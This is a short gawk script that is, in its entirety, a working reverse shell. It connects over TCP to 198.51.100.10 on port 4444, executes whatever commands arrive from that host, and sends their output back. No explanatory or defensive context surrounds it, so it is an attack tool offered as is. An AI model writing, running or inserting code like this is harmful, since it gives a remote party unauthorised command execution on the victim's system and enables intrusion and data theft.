#!/usr/bin/gawk -f
BEGIN {
  s = "/inet/tcp/0/198.51.100.10/4444";
  while ((s |& getline cmd) > 0) {
    while ((cmd | getline out) > 0) print out |& s;
    close(cmd);
  }
}
